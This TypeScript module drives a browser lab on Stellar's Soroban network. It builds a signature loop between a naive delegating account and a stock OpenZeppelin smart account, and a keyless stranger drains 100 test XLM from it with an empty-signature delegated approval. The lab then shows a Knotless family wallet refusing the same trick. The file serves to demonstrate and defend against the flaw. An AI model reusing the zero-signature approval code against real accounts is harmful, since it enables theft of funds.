// The Loop Lab, in the browser: the zero-signature delegation loop built
// from a stock OpenZeppelin smart account, drained by a stranger, and the
// same wallet refused by a Knotless family. Mirrors scripts/loop-lab.mjs.
import { buildWithDelegatesEntry, inspectAuthEntry, Keypair, Operation, xdr } from "@stellar/stellar-sdk";
import { addressVal, Chain, ChainError, STROOPS_PER_XLM, transferOp, type Authorize, type Sent } from "../stellar/chain";
import { DAY_SECS, FAMILY_ERRORS, familyApproval, familyArgs, loadWasm, WASM } from "./contracts";
import { explain, type Cast } from "./flows";
import { createKey, signerVal } from "./keys";
import type { StepLink, Steps } from "./steps";

const sym = (s: string) => xdr.ScVal.scvSymbol(s);
const delegated = (a: string) => xdr.ScVal.scvVec([sym("Delegated"), addressVal(a)]);
const txLink = (sent: Sent): StepLink => ({ kind: "tx", id: sent.hash });
const contractLink = (id: string): StepLink => ({ kind: "contract", id });

/**
 * The OpenZeppelin wallet's "signature": its `Delegated(account)` signer
 * with empty signature bytes, under the wallet's default rule (id 0).
 */
function ozSignature(delegatedTo: string): xdr.ScVal {
  return xdr.ScVal.scvMap([
    new xdr.ScMapEntry({ key: sym("context_rule_ids"), val: xdr.ScVal.scvVec([xdr.ScVal.scvU32(0)]) }),
    new xdr.ScMapEntry({
      key: sym("signers"),
      val: xdr.ScVal.scvMap([new xdr.ScMapEntry({ key: delegated(delegatedTo), val: xdr.ScVal.scvBytes(new Uint8Array(0)) })]),
    }),
  ]);
}

/** Approves `account`'s entry through the OpenZeppelin wallet, with no key at all. */
function zeroSignatureApproval(account: string, ozWallet: string, delegatedTo: string): Authorize {
  return async (entries, validUntil) =>
    entries.map((entry) =>
      inspectAuthEntry(entry).address !== account
        ? entry
        : buildWithDelegatesEntry({
            entry,
            validUntilLedgerSeq: validUntil,
            delegates: [{ address: ozWallet, signature: ozSignature(delegatedTo) }],
          }),
    );
}

export interface LabResult {
  drained: boolean;
  stolen: bigint;
  refusedByKnotless: number;
  realApprovalWorked: boolean;
}

export async function runLoopLab(chain: Chain, payer: Keypair, steps: Steps): Promise<LabResult> {
  const hundred = 100n * STROOPS_PER_XLM;
  const thief = Keypair.random(); // pays its own fee; holds no key of anyone's
  const thiefReady = chain.fund(thief.publicKey());
  thiefReady.catch(() => {});

  const code = await steps.run("Put the lab's contract code on the network (once per network)", async () => {
    const wasm = await Promise.all([WASM.naiveDelegator, WASM.ozWallet, WASM.memberWallet, WASM.family].map(loadWasm));
    const hashes: Uint8Array[] = [];
    for (const w of wasm) hashes.push(await chain.uploadIfMissing(payer, w)); // one at a time: one fee payer
    const [naive, oz, wallet, family] = hashes;
    return { naive, oz, wallet, family, token: await chain.nativeToken(payer) };
  });
  const { token } = code;

  // --- 1. No loop guard ---
  const victim = await steps.run(
    "Deploy a delegating account with no loop guard (the shape of soroban-sdk's ModularAccount example)",
    () => chain.deploy(payer, code.naive, [xdr.ScVal.scvVec([])]),
    contractLink,
  );
  const oz = await steps.run(
    "Deploy a stock OpenZeppelin smart account (stellar-accounts 0.8.0) that lists that account as a Delegated signer",
    () => chain.deploy(payer, code.oz, [xdr.ScVal.scvVec([delegated(victim)])]),
    contractLink,
  );
  await steps.run(
    "The delegating account names the OpenZeppelin account as its signer",
    () => chain.send(payer, Operation.invokeContractFunction({ contract: victim, function: "add_signer_unchecked", args: [addressVal(oz)] })),
    txLink,
  );
  await steps.run("Put 100 test XLM in the delegating account", () => chain.send(payer, transferOp(token, payer.publicKey(), victim, hundred)), txLink);
  await thiefReady;
  const before = await chain.balance(payer.publicKey(), token, thief.publicKey());

  const attack = steps.begin("A stranger with no key asks for all 100 XLM, signing nothing");
  let drained = false;
  try {
    const sent = await chain.sendWithAuth(thief, transferOp(token, victim, thief.publicKey(), hundred), zeroSignatureApproval(victim, oz, victim));
    drained = true;
    attack.done(txLink(sent), "Accepted. The account approved through the OpenZeppelin account, which approved back through the account.");
  } catch (e) {
    attack.refuse(explain(e));
  }
  const stolen = (await chain.balance(payer.publicKey(), token, thief.publicKey())) - before;

  // --- 2. Knotless ---
  const momKey = await createKey("ed25519", "Mom", "Mom's phone");
  const mom = await steps.run("Deploy Mom's Knotless wallet (a leaf: it only checks her own key)", () => chain.deploy(payer, code.wallet, [signerVal(momKey)]), contractLink);
  const family = await steps.run(
    "Create a Knotless family account with Mom as its member, holding 100 test XLM",
    async () => {
      const address = await chain.deploy(
        payer,
        code.family,
        familyArgs({ members: [mom], threshold: 1, soloLimits: { [token]: hundred }, windowSecs: DAY_SECS, leafCodes: [code.wallet] }),
      );
      await chain.send(payer, transferOp(token, payer.publicKey(), address, hundred));
      return address;
    },
    contractLink,
  );
  const cast: Cast = { family, token, wallets: [{ address: mom, name: "Mom" }, { address: oz, name: "The OpenZeppelin account" }] };
  const loopGuard = (e: unknown) => (e instanceof ChainError && e.refusal?.code === 3 ? FAMILY_ERRORS[3] : explain(e, cast));

  let refusedByKnotless = 0;
  const expectRefusal = async (label: string, work: () => Promise<unknown>, why: (e: unknown) => string) => {
    const step = steps.begin(label);
    try {
      const result = (await work()) as Sent | undefined;
      step.done(result?.hash ? txLink(result) : undefined, "Accepted");
    } catch (e) {
      refusedByKnotless++;
      step.refuse(why(e));
    }
  };
  await expectRefusal("The family checks the OpenZeppelin account as a possible member", () => chain.read(payer.publicKey(), family, "check_wallet", [addressVal(oz)]), loopGuard);
  await expectRefusal(
    "Someone founds a Knotless family with the OpenZeppelin account as a member",
    () => chain.deploy(payer, code.family, familyArgs({ members: [oz], threshold: 1, soloLimits: {}, windowSecs: DAY_SECS, leafCodes: [code.wallet] })),
    loopGuard,
  );
  await expectRefusal(
    "The stranger tries the same zero-signature approval on the family account",
    () => chain.sendWithAuth(thief, transferOp(token, family, thief.publicKey(), hundred), zeroSignatureApproval(family, oz, victim)),
    (e) => explain(e, cast),
  );

  const real = steps.begin("Mom's real approval, signed with her own key, still pays 1 XLM");
  let realApprovalWorked = false;
  try {
    const sent = await chain.sendWithAuth(
      payer,
      transferOp(token, family, thief.publicKey(), STROOPS_PER_XLM),
      familyApproval(chain.network.passphrase, family, [{ name: "Mom", wallet: mom, key: momKey }]),
    );
    realApprovalWorked = true;
    real.done(txLink(sent));
  } catch (e) {
    real.fail(explain(e, cast));
  }

  return { drained, stolen, refusedByKnotless, realApprovalWorked };
}
